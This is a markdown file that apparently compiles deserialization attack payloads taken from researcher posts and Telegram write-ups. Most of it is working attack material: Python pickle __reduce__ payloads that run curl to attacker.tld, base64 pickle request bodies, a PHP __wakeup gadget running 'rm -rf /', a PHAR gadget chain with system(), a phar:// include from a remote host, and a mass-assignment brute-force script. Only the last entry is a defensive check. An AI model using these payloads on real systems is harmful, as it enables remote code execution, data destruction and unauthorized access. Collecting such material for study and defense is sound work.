# Payloads — deserialization

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. CVE-2025-30406 ViewState RCE — fixed validation key across Shodan targets
- Researcher: @irsdl
- Post: https://x.com/irsdl/status/1911393741832679646
- Sources: `posts/irsdl/ARCHIVE.md`, `data/x_posts.jsonl`

```
ysoserial.net ViewState plugin + known/fixed validationkey
```

## 2. CVE-2020-0618 SSRS deserialization RCE — empty viewstate parameter required
- Researcher: @irsdl
- Post: https://x.com/irsdl/status/1228280144143540224
- Sources: `posts/irsdl/ARCHIVE.md`, `data/x_posts.jsonl`

```
Include empty viewstate parameter in the SSRS request
```

## 3. 🔴 Critical Bug in Aptos Move VM Allowed Arbitrary Storage Hijack
- Source: `telegram writeups (verbatim excerpts)`

```
1. borrow_global_mut<StolenStateXX>(victim_addr)
2. VM resolves StolenStateXX → StructNameIndex(N)
3. VM checks TTC for (N, []) → FOUND: StructTag("0xDA::vault::VaultState")
4. VM constructs storage key from the stale tag → reads victim's VaultState blob
5. VaultState and StolenStateXX have identical layouts → deserialization succeeds
6. steal function sets balance = 0 → writes back to storage
7. Vault is drained.
```

## 4. Hacking APIs | Insecure Deserialization
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/profile/upload_data  
Authorization: Bearer eyJhbGciOiJIUzI1Ni...  
Content-Type: application/json  
{  
  "data": "gASVJgAAAAAAAAB9lCiMB3VzZXJfaWSUjAMxMjOlLg=="  
}
```

## 5. Hacking APIs | Insecure Deserialization
- Source: `telegram writeups (verbatim excerpts)`

```
import pickle, os, base64  
class MaliciousPayload:  
    def __reduce__(self):  
        return (os.system, ("curl http://attacker.tld?owned=1",))  
payload = base64.b64encode(pickle.dumps(MaliciousPayload()))  
print(payload.decode())
```

## 6. Hacking APIs | Insecure Deserialization
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/profile/upload_data  
Authorization: Bearer eyJhbGciOiJIUzI1Ni...  
Content-Type: application/json  
{  
  "data": "gASVOQAAAAAAAAB9lIwIRXhwbG9pdJSMB29zLnN5c3RlbZSTlJOUKZQu"  
}
```

## 7. Auth Bypasses: Logic Flaws, Race Conditions, and Deserialization. What you need to know🔥🔥
- Source: `telegram writeups (verbatim excerpts)`

```
from concurrent.futures import ThreadPoolExecutor
import requests
common_params = ['role', 'is_admin', 'status', 'user_id']
values = ['admin', 'true', 'active', '0']
def try_param(url, param, value):
    r = requests.post(url, json={param: value})
    return url, param, value, r.status_code, len(r.text)
targets = ['https://target.app/api/update_profile', ...]
with ThreadPoolExecutor(max_workers=10) as ex:
    for t in targets:
        for p in common_params:
            for v in values:
                ex.submit(try_param, t, p, v)
```

## 8. Hacking APIs
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/profile/upload_data
Authorization: Bearer eyJhbGciOiJIUzI1Ni...
Content-Type: application/json
{
  "data": "gASVJgAAAAAAAAB9lCiMB3VzZXJfaWSUjAMxMjOlLg=="
}
```

## 9. Hacking APIs
- Source: `telegram writeups (verbatim excerpts)`

```
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ("curl http://attacker.tld?owned=1",))
payload = base64.b64encode(pickle.dumps(Exploit()))…
```

## 10. The Evolution of Deserialization Attacks
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
class Exploit {
    public function __wakeup() {
        // Code that runs during deserialization
        system('rm -rf /'); // Dangerous payload
    }
}
$serializedObject = serialize(new Exploit());
file_put_contents('malicious.txt', $serializedObject);
// Later, if deserialized...
$object = unserialize(file_get_contents('malicious.txt'));
```

## 11. Advanced Techniques and Defenses Against PHAR Deserialization Exploits
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
class Gadget1 {
    public function __destruct() {
        // This destructor calls another method or class
        new Gadget2();
    }
}
class Gadget2 {
    public function __construct() {
        // Executes malicious code
        system('id > /tmp/hacked');
    }
}
$phar = new Phar('exploit.phar');
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->setMetadata(new Gadget1());
$phar->addFromString('test.txt', 'test');
$phar->stopBuffering();
?>
```

## 12. Advanced Techniques and Defenses Against PHAR Deserialization Exploits
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
include('phar://http://malicious.example.com/exploit.phar/test.txt');
```

## 13. Advanced Techniques and Defenses Against PHAR Deserialization Exploits
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
function safe_file_exists($path) {
    // Validate the path to ensure it doesn't contain any malicious prefixes
    if (strpos($path, 'phar://') !== false) {
        throw new Exception("Invalid file path");
    }
    return file_exists($path);
}
// Example usage
try {
    $result = safe_file_exists($_GET['file']);
} catch (Exception $e) {
    echo "Error: " . $e->getMessage();
}
?>
```
